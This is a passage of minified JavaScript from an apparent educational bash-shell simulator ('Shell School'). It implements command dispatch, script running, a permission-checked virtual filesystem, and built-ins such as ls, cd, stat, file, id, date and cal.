`)}if(!n.length){for(let[l,d]of r)this.set(l.name,l.add?this.get(l.name)+d:d);return r.length&&this.note("assign",r[0][0].name),this.withRedirs(t,o,async()=>0)}let a=r.length?{...this.vars}:null;for(let[l,d]of r)this.set(l.name,d);try{return await this.withRedirs(t,o,l=>this.invoke(n,l))}finally{a&&(this.vars=a)}}find(t){if(t.includes("/"))return{kind:"path",path:this.abs(t)};if(this.funcs[t])return{kind:"func"};if(st.has(t))return{kind:"builtin"};for(let o of this.vars.PATH?.split(":")??[]){let n=ce(o||".",this.cwd)+"/"+t,s=this.vfs.tryGet(n);if(s&&s.t==="f"&&this.vfs.can(s,"x",this.who))return{kind:"path",path:n}}return null}async invoke(t,o){let[n,...s]=t,r=this.context(n,s,o),a=this.find(n);this.note("invoke",n,s);let l;try{if(!a){let d=vs(n,Object.keys(this.cmds));return this.note("not-found",n),this.missing.has(n)||co[n]?o.err(`Command '${n}' not found, but can be installed with:
sudo apt install ${co[n]??n}
`):d?o.err(`Command '${n}' not found, did you mean:
  command '${d}' from deb ${Yo[d]??"coreutils"}
Try: sudo apt install <deb name>
`):o.err(`${n}: command not found
`),127}if(a.kind==="func"){let d=this.pos;this.pos=s;try{l=await this.exec(this.funcs[n],o)}catch(c){if(c instanceof ft&&c.kind==="return")l=c.code;else throw c}finally{this.pos=d}}else if(a.kind==="builtin")l=await this.cmds[n](r);else{let d=this.vfs.tryGet(a.path,{who:this.who});if(d||this.vfs.get(a.path,{who:this.who}),d.t==="d")return o.err(`bash: ${n}: Is a directory
`),126;if(!this.vfs.can(d,"x",this.who))return o.err(`bash: ${n}: Permission denied
`),this.note("exec-denied",a.path),126;let c=de(this.vfs.real(a.path));if(d.bin){if(!this.cmds[c])return o.err(`bash: ${n}: cannot execute binary file: Exec format error
`),126;l=await this.cmds[c](r)}else l=await this.script(d.data,n,s,o,a.path)}}catch(d){if(d instanceof ne)o.err(`${a?.kind==="path"&&n.includes("/")?"bash":n}: ${a?.kind==="path"&&n.includes("/")?n+": ":d.path?this.pretty(d.path)+": ":""}${d.message}
`),l=a?.kind==="path"&&n.includes("/")?127:1;else if(d instanceof Q)o.err(d.message+`
`),l=d.code;else if(!this.strict&&[TypeError,RangeError,SyntaxError].some(c=>d instanceof c))console.debug(n,s,d),o.err(`${n}: invalid argument
`),l=2;else throw d}return this.note("ran",n,s,l??0,o),l??0}async script(t,o,n,s,r,a={}){let l=/^#!\s*(\S+)(?:\s+(\S+))?/.exec(t),d=de(l?.[1]==="/usr/bin/env"?l[2]??"":l?.[1]??"bash");if(!["bash","sh","dash"].includes(d)&&!a.forced)return s.err(`${o}: this lab can run bash scripts, but not ${d} scripts
`),126;let c={flags:this.flags,pos:this.pos,sn:this.scriptName,vars:{...this.vars},cwd:this.cwd,funcs:{...this.funcs},aliases:this.aliases};this.pos=n,this.scriptName=o,this.aliases={},this.flags={...a};for(let h of Object.keys(this.vars))this.exported.has(h)||delete this.vars[h];this.note("script",r??o);try{return await this.exec(tt(t),{...s,sub:!0})}catch(h){if(h instanceof mt)return h.code;if(h instanceof Me||h instanceof fe)return s.err(`${o}: ${h.message||"syntax error: unexpected end of file"}
`),2;throw h}finally{this.flags=c.flags,this.pos=c.pos,this.scriptName=c.sn,this.vars=c.vars,this.cwd=c.cwd,this.funcs=c.funcs,this.aliases=c.aliases}}checkSyntax(t,o,n){try{return tt(t),0}catch(s){return n.err(`${o}: ${s.message||"syntax error: unexpected end of file"}
`),2}}context(t,o,n){let s=this;return{name:t,args:o,sh:s,io:n,vfs:this.vfs,who:this.who,out:n.out,err:n.err,tty:n.tty,term:this.term,stdin:n.in,abs:r=>s.abs(r),wait:r=>n.job?n.job.wait(r):new Promise(a=>setTimeout(a,r)),input(r,{dash:a=!0}={}){if(!r.length)return[{name:"-",text:n.in??""}];let l=[],d=0;for(let c of r){if(c==="-"&&a){l.push({name:"-",text:n.in??""});continue}try{let h=s.abs(c);l.push({name:c,text:s.vfs.read(h,s.who),path:h}),s.note("read",h)}catch(h){if(!(h instanceof ne))throw h;n.err(`${t}: ${t==="head"||t==="tail"?`cannot open '${c}' for reading`:c}: ${h.message}
`),s.note("denied",s.abs(c)),d=1}}return l.bad=d,l},exit:r=>{throw new mt(r)},loop:(r,a)=>{let l=new ft(r);throw l.code=a,l},sub:r=>s.exec(tt(r),n)}}},Q=class extends Error{constructor(t,o=1){super(t),this.code=o}};st=new Set(["cd","echo","pwd","export","unset","alias","unalias","history","type","exit","logout","jobs","fg","bg","set","env_","read","test","[","true","false","printf","source",".","umask","wait","kill","break","continue","return","shift","help","local","pushd","popd","dirs","command","eval",":"]),co={htop:"htop",nmap:"nmap",python:"python3",jq:"jq",cowsay:"cowsay",sl:"sl",ncdu:"ncdu",tmux:"tmux"},Yo={grep:"grep",find:"findutils",ps:"procps",top:"procps",less:"less",nano:"nano",vim:"vim",tar:"tar",curl:"curl",wget:"wget",ssh:"openssh-client",man:"man-db",sed:"sed",awk:"gawk"}});var nn={};Oo(nn,{C:()=>le,applyMode:()=>Qo,cmds:()=>L,columns:()=>Rt,complete:()=>Pt,fileType:()=>Yt,human:()=>We,lines:()=>we,lsTime:()=>Kt,manPage:()=>on,nameColor:()=>Gt,printf:()=>tn,strftime:()=>me,test:()=>rt,withHelp:()=>uo});function me(e,t){let o=new Date(t),n=o.getUTCFullYear(),s=o.getUTCMonth(),r=o.getUTCDate(),a=o.getUTCHours(),l=o.getUTCMinutes(),d=o.getUTCSeconds(),c=o.getUTCDay(),h=Math.floor((Date.UTC(n,s,r)-Date.UTC(n,0,1))/864e5)+1,p=["Sunday","Monday","Tuesday","Wednesday","Thursday","Friday","Saturday"],u=["January","February","March","April","May","June","July","August","September","October","November","December"],m={Y:n,m:wt(s+1),d:wt(r),e:String(r).padStart(2),H:wt(a),I:wt(a%12||12),M:wt(l),S:wt(d),y:wt(n%100),a:xs[c],A:p[c],b:Jo[s],h:Jo[s],B:u[s],j:String(h).padStart(3,"0"),p:a<12?"AM":"PM",Z:"UTC",z:"+0000",u:c||7,w:c,s:Math.floor(t/1e3),n:`
`,t:"	","%":"%",N:String(t%1e3).padStart(3,"0")+"000000"};return e.replace(/%F/g,"%Y-%m-%d").replace(/%T/g,"%H:%M:%S").replace(/%R/g,"%H:%M").replace(/%D/g,"%m/%d/%y").replace(/%c/g,"%a %b %e %H:%M:%S %Y").replace(/%x/g,"%m/%d/%Y").replace(/%X/g,"%H:%M:%S").replace(/%(.)/g,(f,w)=>m[w]??"%"+w)}function Gt(e,t,o,n){return e.t==="d"?e.mode&512&&e.mode&2?le.stk:le.dir:e.t==="l"?o&&!o.exists(n)?le.bad:le.link:e.mode&2048?le.suid:e.mode&73?le.exe:/\.(tar|gz|tgz|zip|bz2|xz|deb|7z)$/.test(t)?le.arc:/\.(png|jpe?g|gif|svg|webp)$/.test(t)?le.img:""}function Rt(e,t){if(!e.length)return"";let o=e.length;for(let n=Math.min(o,12);n>1;n--){let s=Math.ceil(o/n),r=[];for(let a=0;a<n;a++){let l=e.slice(a*s,(a+1)*s);if(!l.length)break;r.push(Math.max(...l.map(d=>d.w)))}if(r.reduce((a,l)=>a+l,0)+2*(r.length-1)<=t&&r.length>1){let a="";for(let l=0;l<s;l++){let d="";for(let c=0;c<r.length;c++){let h=e[c*s+l];h&&(d+=h.s+((c+1)*s+l<o?" ".repeat(r[c]-h.w+2):""))}a+=d+`
`}return a}}return e.map(n=>n.s+`
`).join("")}function Yt(e){if(e.t==="d")return e.mode&512?"sticky, directory":"directory";if(e.t==="l")return`symbolic link to ${e.target}`;let t=e.dyn?e.dyn():e.data;if(!t.length)return"empty";for(let[o,n]of Ts){let s=o.exec(t);if(s)return typeof n=="function"?n(s):n}return t.slice(257,262)==="ustar"?"POSIX tar archive (GNU)":/^#!\s*\/(usr\/)?bin\/(env )?(ba)?sh/.test(t)?"Bourne-Again shell script, ASCII text executable":/^#!.*python/.test(t)?"Python script, ASCII text executable":/^<\?php/.test(t)?"PHP script, ASCII text":/^\s*<!doctype html|^\s*<html/i.test(t)?"HTML document, ASCII text":/^\s*[[{]/.test(t)&&/[\]}]\s*$/.test(t)?"JSON text data":/^-----BEGIN OPENSSH PRIVATE KEY/.test(t)?"OpenSSH private key":e.bin?"data":/\.csv$/.test("")?"CSV text":(/[^\x00-\x7f]/.test(t)?"Unicode text, UTF-8 text":"ASCII text")+(t.split(`
`).some(o=>o.length>300)?", with very long lines":"")}function Xo(e,t,o){let n=e.name==="mv",[s,r]=X(e,n?"finvut:":"rRapfinvut:",{recursive:"r",archive:"a",force:"f",interactive:"i","no-clobber":"n",verbose:"v",preserve:"p",update:"u","target-directory:":"t"}),a=s.t?[...r,s.t]:r;Je(e,a,2);let l=a.at(-1),d=a.slice(0,-1),c=e.abs(l),h=e.vfs.tryGet(c,{who:e.who}),p=0;return d.length>1&&h?.t!=="d"?(e.err(`${e.name}: target '${l}'${h?" is not a directory":": No such file or directory"}
`),1):(async()=>{for(let u of d){let m=e.abs(u),f=c,w=l;try{let g=e.vfs.get(m,{who:e.who,follow:!n});if(h?.t==="d")f=ce(de(m),c),w=l.replace(/\/$/,"")+"/"+de(m);else if(l.endsWith("/"))throw Object.assign(new ne("ENOTDIR"),{cr:!0});if(g.t==="d"&&!n&&!(s.r||s.R||s.a)){e.err(`cp: -r not specified; omitting directory '${u}'
`),p=1;continue}if(m===f){e.err(`${e.name}: '${u}' and '${w}' are the same file
`),p=1;continue}if(g.t==="d"&&(f+"/").startsWith(m+"/")){e.err(`${e.name}: cannot ${n?"move":"copy"} ${n?`'${u}' to a subdirectory of itself, '${w}'`:`a directory, '${u}', into itself, '${w}'`}
`),p=1;continue}let y=e.vfs.tryGet(f,{who:e.who});if(y){if(s.n||s.i&&!/^y/i.test(await e.term.ask(`${e.name}: overwrite '${w}'? `)))continue;if(y.t==="d"&&g.t!=="d"){e.err(`${e.name}: cannot overwrite directory '${w}' with non-directory
`),p=1;continue}}n||e.sh.note("read",m),t(m,f,s),s.v&&e.out(n?`renamed '${u}' -> '${w}'
`:`'${u}' -> '${w}'
`)}catch(g){if(!(g instanceof ne))throw g;let y=!e.vfs.tryGet(m,{who:e.who,follow:!1});e.err(g.code==="EACCES"&&!y&&!n&&!e.vfs.can(e.vfs.get(m),"r",e.who)?`cp: cannot open '${u}' for reading: Permission denied
`:y?`${e.name}: cannot stat '${u}': ${g.message}
`:n?`mv: cannot move '${u}' to '${w}': ${g.message}
`:`cp: cannot create regular file '${w}': ${g.message}
`),p=1}}return p})()}function Qo(e,t,o){if(/^[0-7]{1,4}$/.test(e))return parseInt(e,8);let n=t.mode;for(let s of e.split(",")){let r=/^([ugoa]*)((?:[+\-=](?:[rwxXst]*|[ugo]))+)$/.exec(s);if(!r)return null;let a=r[1]||"a",l=r[1]?511:511&~o;for(let[,d,c]of r[2].matchAll(/([+\-=])([rwxXst]*|[ugo])/g)){let h=0;if(/^[ugo]$/.test(c)){let f=n>>{u:6,g:3,o:0}[c]&7;h=f|f<<3|f<<6}else c.includes("r")&&(h|=292),c.includes("w")&&(h|=146),(c.includes("x")||c.includes("X")&&(t.t==="d"||n&73))&&(h|=73);let p=0;/[ua]/.test(a)&&(p|=448),/[ga]/.test(a)&&(p|=56),/[oa]/.test(a)&&(p|=7);let u=0;c.includes("s")&&(/[ua]/.test(a)&&(u|=2048),/[ga]/.test(a)&&(u|=1024)),c.includes("t")&&(u|=512);let m=h&p&l|u;d==="+"?n|=m:d==="-"?n&=~m:n=n&~p|m}}return n}function tn(e,t){let o="",n=0,s=po(e),r=()=>{o+=s.replace(/%([-+ 0#]*)(\*|\d+)?(?:\.(\d+))?([sdiufxXocbeq%])/g,(a,l,d,c,h)=>{if(h==="%")return"%";d==="*"&&(d=t[n++]);let p=t[n++]??"",u;if(h==="s"||h==="b"||h==="q")u=h==="b"?po(p):p,c&&(u=u.slice(0,+c));else if(h==="c")u=p[0]??"";else{let m=p.startsWith("'")||p.startsWith('"')?p.charCodeAt(1):Number(p)||0;u=h==="f"?m.toFixed(+(c??6)):h==="e"?m.toExponential(+(c??6)):h==="x"?Math.trunc(m).toString(16):h==="X"?Math.trunc(m).toString(16).toUpperCase():h==="o"?Math.trunc(m).toString(8):String(Math.trunc(m)),l.includes("+")&&m>=0&&(u="+"+u)}return d=+(d||0),l.includes("-")?u.padEnd(d):l.includes("0")&&h!=="s"?u[0]==="-"?"-"+u.slice(1).padStart(d-1,"0"):u.padStart(d,"0"):u.padStart(d)})};do r();while(n<t.length&&n>0&&/%[^%]/.test(s));return o}function rt(e,t){let o=r=>{if(!/^\s*-?\d+\s*$/.test(r))throw new Q(`bash: ${t.name}: ${r}: integer expression expected`,2);return+r},n=e.indexOf("-o");if(n>0)return rt(e.slice(0,n),t)||rt(e.slice(n+1),t);let s=e.indexOf("-a");if(s>0)return rt(e.slice(0,s),t)&&rt(e.slice(s+1),t);if(e[0]==="!")return!rt(e.slice(1),t);if(!e.length)return!1;if(e.length===1)return e[0]!=="";if(e.length===2){let[r,a]=e;if(r==="-z")return a==="";if(r==="-n")return a!=="";let l=t.abs(a),d=t.vfs.tryGet(l,{who:t.who}),c=t.vfs.tryGet(l,{follow:!1}),h={e:()=>!!d,f:()=>d?.t==="f",d:()=>d?.t==="d",L:()=>c?.t==="l",h:()=>c?.t==="l",r:()=>d&&t.vfs.can(d,"r",t.who),w:()=>d&&t.vfs.can(d,"w",t.who),x:()=>d&&t.vfs.can(d,"x",t.who),s:()=>d&&t.vfs.size(d)>0,u:()=>d&&!!(d.mode&2048)}[r[1]];if(r.length===2&&h)return!!h();throw new Q(`bash: ${t.name}: ${r}: unary operator expected`,2)}if(e.length===3){let[r,a,l]=e,d={"=":()=>r===l,"==":()=>r===l,"!=":()=>r!==l,"-eq":()=>o(r)===o(l),"-ne":()=>o(r)!==o(l),"-lt":()=>o(r)<o(l),"-le":()=>o(r)<=o(l),"-gt":()=>o(r)>o(l),"-ge":()=>o(r)>=o(l),"<":()=>r<l,">":()=>r>l,"-nt":()=>(t.vfs.tryGet(t.abs(r))?.m??0)>(t.vfs.tryGet(t.abs(l))?.m??0)}[a];if(d)return d();throw new Q(`bash: ${t.name}: ${a}: binary operator expected`,2)}throw new Q(`bash: ${t.name}: too many arguments`,2)}function on(e){let t=ke[e];if(!t)return null;let o=(a,l,d=74)=>{let c=[],h="";for(let p of a.split(" "))(h+" "+p).length>d-l?(c.push(h),h=p):h=h?h+" "+p:p;return c.push(h),c.map(p=>" ".repeat(l)+p).join(`
`)},n=e.toUpperCase()+`(${t.sec??1})`,s=a=>`${le.b}${a}${le.r}
`,r=`${n}${"User Commands".padStart(Math.floor(91/2)-n.length)}${n.padStart(78-Math.floor(91/2))}

${s("NAME")}       ${e} - ${t.sum}

${s("SYNOPSIS")}${t.syn.split(`
`).map(a=>"       "+a).join(`
`)}

${s("DESCRIPTION")}${o(t.desc??t.sum[0].toUpperCase()+t.sum.slice(1)+".",7)}
`;return t.opts?.length&&(r+=`
${s("OPTIONS")}`+t.opts.map(([a,l])=>`       ${le.b}${a}${le.r}
${o(l,14)}
`).join(`
`)),t.ex?.length&&(r+=`
${s("EXAMPLES")}`+t.ex.map(([a,l])=>`       ${le.grn}${a}${le.r}
${o(l,14)}
`).join(`
`)),t.see&&(r+=`
${s("SEE ALSO")}       ${t.see}
`),r+`
Shell School${n.padStart(66)}
`}function uo(){for(let e of Object.keys(L)){let t=L[e];["echo","printf","[","test","cowsay"].includes(e)||(L[e]=o=>{if(o.args.includes("--help")&&ke[e]&&o.args.indexOf("--help")===o.args.length-1&&(e!=="sudo"&&e!=="xargs"||o.args.length===1)){let n=ke[e];return o.out(`Usage: ${n.syn.replace(/\n/g,`
  or:  `)}
${n.sum[0].toUpperCase()+n.sum.slice(1)}.

`+(n.opts??[]).map(([s,r])=>(s.length>21?`  ${s}
${" ".repeat(26)}`:`  ${s}`.padEnd(26))+r+`
`).join("")),o.sh.note("help",e),0}return o.args[0]==="--version"?(o.out(`${e} (Shell School simulation) 1.0
`),0):t(o)})}}var le,L,Jo,xs,wt,we,We,Zo,Kt,Ts,Je,en,po,at=Nt(()=>{Ne();gt();Lt();le={r:"\x1B[0m",b:"\x1B[1m",dir:"\x1B[1;34m",exe:"\x1B[1;32m",link:"\x1B[1;36m",arc:"\x1B[1;31m",img:"\x1B[1;35m",red:"\x1B[1;31m",grn:"\x1B[32m",cyn:"\x1B[36m",mag:"\x1B[35m",yel:"\x1B[33m",dim:"\x1B[2m",bad:"\x1B[40;31;1m",stk:"\x1B[30;42m",suid:"\x1B[37;41m"},L=Object.create(null),Jo=["Jan","Feb","Mar","Apr","May","Jun","Jul","Aug","Sep","Oct","Nov","Dec"],xs=["Sun","Mon","Tue","Wed","Thu","Fri","Sat"],wt=e=>String(e).padStart(2,"0"),we=e=>{if(e==="")return[];let t=e.split(`
`);return t.at(-1)===""&&t.pop(),t},We=e=>{if(e<1024)return String(e);let t="KMGTP",o=-1;do e/=1024,o++;while(e>=1024&&o<4);return(e<10?(Math.ceil(e*10)/10).toFixed(1):String(Math.ceil(e)))+t[o]},Zo=(e,t,o,n)=>{e.err(`${e.name}: ${t} '${o}': ${n.message}
`)};Kt=(e,t)=>t-e>15778476e3||e>t+864e5?me("%b %e  %Y",e):me("%b %e %H:%M",e);L.pwd=e=>{e.out(e.sh.cwd+`
`)};L.cd=e=>{let t=e.args.filter(r=>r!=="-P"&&r!=="-L");if(t.length>1)return e.err(`bash: cd: too many arguments
`),1;let o=t[0]??e.sh.vars.HOME,n=o==="-";if(n&&(o=e.sh.vars.OLDPWD,!o))return e.err(`bash: cd: OLDPWD not set
`),1;let s=e.abs(o||".");try{let r=e.vfs.get(s,{who:e.who});if(r.t!=="d")throw new ne("ENOTDIR");if(!e.vfs.can(r,"x",e.who))throw new ne("EACCES")}catch(r){return e.err(`bash: cd: ${o}: ${r.message}
`),e.sh.note("denied",s),1}e.sh.vars.OLDPWD=e.sh.cwd,e.sh.cwd=s,e.sh.vars.PWD=s,n&&e.out(s+`
`),e.sh.note("cwd",s,t[0]??"~")};L.pushd=e=>{let t=e.sh.cwd,o=L.cd(e);if(o)return o;e.sh.dirs.unshift(t),L.dirs(e)};L.popd=e=>{let t=e.sh.dirs.shift();if(!t)return e.err(`bash: popd: directory stack empty
`),1;e.sh.vars.OLDPWD=e.sh.cwd,e.sh.cwd=t,e.sh.note("cwd",t),L.dirs(e)};L.dirs=e=>{e.out([e.sh.cwd,...e.sh.dirs].map(t=>t.startsWith(e.who.home)?"~"+t.slice(e.who.home.length):t).join(" ")+`
`)};L.whoami=e=>{e.out(e.who.name+`
`)};L.hostname=e=>{e.out((e.args[0]==="-I"?(e.sh.net.ip??"10.20.4.17")+" ":e.sh.host+(e.args[0]==="-f"?"."+(e.sh.net.domain??"harbourline.lab"):""))+`
`)};L.id=e=>{let[t,o]=X(e,"unGg"),n=o[0]??e.who.name,s=e.sh.users[n];if(!s)return e.err(`id: '${o[0]}': no such user
`),1;let r=a=>e.sh.users._groups?.[a]??s.gid;t.u?e.out((t.n?n:s.uid)+`
`):t.G?e.out(s.groups.map(a=>t.n?a:r(a)).join(" ")+`
`):t.g?e.out((t.n?s.group:s.gid)+`
`):e.out(`uid=${s.uid}(${n}) gid=${s.gid}(${s.group}) groups=${s.groups.map(a=>`${r(a)}(${a})`).join(",")}
`)};L.groups=e=>{let t=e.args[0],o=e.sh.users[t??e.who.name];if(!o||t==="_groups")return e.err(`groups: '${t}': no such user
`),1;e.out((t?t+" : ":"")+o.groups.join(" ")+`
`)};L.uname=e=>{let[t]=X(e,"asnrmovpi"),o={s:"Linux",n:e.sh.host,r:"6.8.0-49-generic",v:"#49-Ubuntu SMP PREEMPT_DYNAMIC",m:"x86_64",o:"GNU/Linux"};e.out((t.a?Object.values(o):(Object.keys(t).length?Object.keys(o).filter(n=>t[n]):["s"]).map(n=>o[n])).join(" ")+`
`)};L.date=e=>{let[t,o]=X(e,"uId:R",{utc:"u","date:":"d","iso-8601":"I"}),n=e.sh.now();if(t.d){let s=t.d.startsWith("@")?+t.d.slice(1)*1e3:Date.parse(/\d:\d/.test(t.d)?t.d+" UTC":t.d),r=/^(yesterday|tomorrow|now|today)$/.exec(t.d);if(r)n+={yesterday:-864e5,tomorrow:864e5}[r[1]]??0;else{if(Number.isNaN(s))return e.err(`date: invalid date '${t.d}'
`),1;n=s}}e.out(me(o[0]?.startsWith("+")?o[0].slice(1):t.I?"%F":"%a %b %e %H:%M:%S %Z %Y",n)+`
`)};L.cal=e=>{let t=new Date(e.sh.now()),o=t.getUTCFullYear(),n=t.getUTCMonth(),s=!1,r=e.args.filter(c=>c!=="-1"),a=["january","february","march","april","may","june","july","august","september","october","november","december"],l=c=>{let h=/^\d+$/.test(c)?+c-1:a.findIndex(p=>c.length>2&&p.startsWith(c.toLowerCase()));if(h<0||h>11)throw new Q(`cal: ${c} is neither a month number (1..12) nor a name`,1);return h};if(r.length>2)throw new Q(`cal: bad usage
Try 'cal --help' for more information.`,1);if(r.length===2?(n=l(r[0]),o=+r[1]):r[0]==="-y"?s=!0:r.length&&(/^\d{3,4}$/.test(r[0])?(o=+r[0],s=!0):n=l(r[0])),!(o>=1&&o<=9999))throw new Q("cal: year is not in the range 1..9999",1);let d=c=>{let h=new Date(Date.UTC(o,c,1)).getUTCDay(),p=new Date(Date.UTC(o,c+1,0)).getUTCDate(),u=`${a[c][0].toUpperCase()}${a[c].slice(1)} ${o}`,m=" ".repeat(Math.floor((20-u.length)/2))+u+`
Su Mo Tu We Th Fr Sa
`+"   ".repeat(h);for(let f=1;f<=p;f++)m+=(f===t.getUTCDate()&&c===t.getUTCMonth()&&o===t.getUTCFullYear()&&e.tty?`\x1B[7m${String(f).padStart(2)}\x1B[0m`:String(f).padStart(2))+((f+h)%7===0||f===p?`
`:" ");return m};e.out(s?a.map((c,h)=>d(h)).join(`
`):d(n))};L.uptime=e=>{e.out(` ${me("%T",e.sh.now())} up 41 days,  6:12,  2 users,  load average: 0.18, 0.22, 0.19
`)};L.clear=e=>{e.term.clear()};L.reset=L.clear;L.tty=e=>{e.out(`/dev/pts/0
`)};L.ls=e=>{let[t,o]=X(e,"laA1htSrRdiFsnpcoGgU",{all:"a","almost-all":"A","human-readable":"h",reverse:"r",recursive:"R",directory:"d",inode:"i",classify:"F",color:"color","color:":"color","time-style:":"ts"},{code:2}),n=t.color?t.color!=="never"&&(t.color!=="auto"||e.tty)&&(t.color!==!0||!0):e.tty,s=0,r=e.sh.now();(t.n||t.o||t.g)&&(t.l=!0);let a=(w,g,y)=>{let b=n?Gt(g,w,e.vfs,y):"",C=e.tty&&/[\s'"()&;$*?]/.test(w)?w.includes("'")?`"${w}"`:`'${w}'`:w,H=t.F?g.t==="d"?"/":g.t==="l"?"@":g.mode&73?"*":"":t.p&&g.t==="d"?"/":"";return{s:(t.i?g.ino+" ":"")+(b?b+C+le.r:C)+H,w:(t.i?String(g.ino).length+1:0)+C.length+H.length}},l=w=>{let g=t.t?(C,H)=>H[1].m-C[1].m:t.S?(C,H)=>e.vfs.size(H[1])-e.vfs.size(C[1]):()=>0;if(w=[...w].sort(g),t.r&&w.reverse(),!t.l){let C=w.map(([H,A,P])=>a(H,A,P));e.out(e.tty&&!t[1]?Rt(C,e.term?.cols??80):C.map(H=>H.s+`
`).join(""));return}let y=w.map(([C,H,A])=>{let P=e.vfs.size(H);return[Ce(H),String(H.t==="d"?2+[...H.c.values()].filter(_=>_.t==="d").length:H.links??1),t.g?null:t.n?String(e.sh.users[H.u]?.uid??0):H.u,t.o?null:t.n?String(e.sh.users._groups?.[H.g]??0):H.g,t.h?We(P):String(P),Kt(H.m,r),a(C,H,A).s+(H.t==="l"?" -> "+(n&&e.vfs.exists(A)?Gt(e.vfs.get(A),de(H.target))+H.target+le.r:H.target):"")]}),b=[0,1,2,3,4].map(C=>Math.max(0,...y.map(H=>H[C]?.length??0)));e.out(y.map(C=>[C[0],C[1].padStart(b[1]),C[2]?.padEnd(b[2]),C[3]?.padEnd(b[3]),C[4].padStart(b[4]),C[5],C[6]].filter(H=>H!=null).join(" ")+`
`).join(""))},d=w=>{let g=w.reduce((y,[,b])=>y+(b.t==="l"?0:Math.ceil(e.vfs.size(b)/4096)*4),0);return t.h?We(g*1024):g},c=w=>{let g=e.vfs.list(w,e.who).map(([y,b])=>[y,b,ce(y,w)]);if(!t.a&&!t.A&&(g=g.filter(([y])=>!y.startsWith("."))),t.a){let y=e.vfs.get(w),b=e.vfs.get(xe(w));g=[[".",y,w],["..",b,xe(w)],...g]}return g},h=[],p=[];for(let w of o.length?o:["."]){let g=e.abs(w);try{let y=e.vfs.get(g,{who:e.who,follow:!t.l&&!t.d}),b=y.t==="l"&&w.endsWith("/");(y.t==="d"||b)&&!t.d?p.push([w,g]):h.push([w,y,g])}catch(y){e.err(`ls: cannot access '${w}': ${y.message}
`),s=2}}h.length&&l(h);let u=p.length>1||h.length||o.length>1||t.R,m=!h.length,f=(w,g)=>{m||e.out(`
`),m=!1,u&&e.out(w+`:
`);let y;try{y=c(g)}catch(b){e.err(`ls: cannot open directory '${w}': ${b.message}
`),e.sh.note("denied",g),s=2;return}if(t.l&&e.out(`total ${d(y)}
`),l(y),e.sh.note("listed",g),t.R)for(let[b,C,H]of y)C.t==="d"&&b!=="."&&b!==".."&&f(w.replace(/\/$/,"")+"/"+b,H)};for(let[w,g]of p)f(w,g);return s};L.dir=L.ls;L.tree=e=>{let[t,o]=X(e,"adL:fph",{}),n=0,s=0,r=t.L?+t.L:99;for(let a of o.length?o:["."]){let l=e.abs(a);if(!e.vfs.exists(l)){e.out(`${a}  [error opening dir]
`);continue}e.out((e.tty?le.dir+a+le.r:a)+`
`);let d=(c,h,p)=>{if(p>r)return;let u;try{u=e.vfs.list(c,e.who)}catch{return}u=u.filter(([m,f])=>(t.a||!m.startsWith("."))&&(!t.d||f.t==="d")),u.forEach(([m,f],w)=>{let g=w===u.length-1,y=e.tty?Gt(f,m,e.vfs,ce(m,c)):"";e.out(`${h}${g?"└── ":"├── "}${t.p?`[${Ce(f)}]  `:""}${y}${m}${y?le.r:""}${f.t==="l"?" -> "+f.target:""}
`),f.t==="d"?(n++,d(ce(m,c),h+(g?"    ":"│   "),p+1)):s++})};d(l,"",1)}e.out(`
${n} director${n===1?"y":"ies"}${t.d?"":`, ${s} file${s===1?"":"s"}`}
`)};L.stat=e=>{let[t,o]=X(e,"c:L",{"format:":"c"});if(!o.length)throw new Q(`stat: missing operand
Try 'stat --help' for more information.`);let n=0;for(let s of o){let r;try{r=e.vfs.get(e.abs(s),{who:e.who,follow:!!t.L})}catch(p){e.err(`stat: cannot statx '${s}': ${p.message}
`),n=1;continue}let a=e.vfs.size(r),l={d:"directory",f:a?"regular file":"regular empty file",l:"symbolic link"}[r.t],d=e.sh.users[r.u]?.uid??0,c=e.sh.users._groups?.[r.g]??0,h=me("%F %T.000000000 +0000",r.m);if(t.c){e.out(t.c.replace(/%(.)/g,(p,u)=>({a:St(r),A:Ce(r),U:r.u,G:r.g,u:d,g:c,s:a,n:s,F:l,y:h,Y:Math.floor(r.m/1e3),i:r.ino,h:r.links??2})[u]??"%"+u)+`
`);continue}e.out(`  File: ${s}${r.t==="l"?" -> "+r.target:""}
  Size: ${String(a).padEnd(10)}	Blocks: ${String(Math.ceil(a/4096)*8).padEnd(10)} IO Block: 4096   ${l}
Device: 252,1	Inode: ${r.ino}      Links: ${r.links??2}
Access: (${r.mode.toString(8).padStart(4,"0")}/${Ce(r)})  Uid: (${String(d).padStart(5)}/${r.u.padStart(8)})   Gid: (${String(c).padStart(5)}/${r.g.padStart(8)})
Access: ${h}
Modify: ${h}
Change: ${h}
 Birth: ${h}
`)}return n};Ts=[[/^\x7fELF/,"ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped"],[/^MZ/,"PE32+ executable (GUI) x86-64, for MS Windows, 6 sections"],[/^\x89PNG/,"PNG image data, 1280 x 720, 8-bit/color RGBA, non-interlaced"],[/^\xff\xd8\xff/,"JPEG image data, JFIF standard 1.01, aspect ratio, density 72x72, segment length 16, baseline, precision 8, 1600x1200, components 3"],[/^GIF8/,"GIF image data, version 89a, 480 x 270"],[/^%PDF-(\d\.\d)/,e=>`PDF document, version ${e[1]}`],[/^PK\x03\x04/,"Zip archive data, at least v2.0 to extract, compression method=store"],[/^\x1f\x8b/,"gzip compressed data, from Unix"],[/^SQLite format 3/,"SQLite 3.x database"]];L.file=e=>{let[t,o]=X(e,"bi",{brief:"b"});if(!o.length)throw new Q("Usage: file [-b] [file ...]");let n=Math.max(...o.map(s=>s.length));for(let s of o){let r;try{let a=e.vfs.get(e.abs(s),{who:e.who,follow:!1});r=a.t==="f"&&!e.vfs.can(a,"r",e.who)?"regular file, no read permission":Yt(a),e.sh.note("filetype",e.abs(s))}catch{r=`cannot open \`${s}' (No such file or directory)`}e.out((t.b?"":`${s}:`.padEnd(n+2))+r+`
`)}};Je=(e,t,o=1)=>{if(t.length<o)throw new Q(`${e.name}: missing ${t.length?`destination file operand after '${t[0]}'`:e.name==="mkdir"||e.name==="rm"||e.name==="rmdir"||o===1?"operand":"file operand"}
Try '${e.name} --help' for more information.`)};L.touch=e=>{let[t,o]=X(e,"acmd:t:r:",{"date:":"d"});if(!o.length)throw new Q(`touch: missing file operand
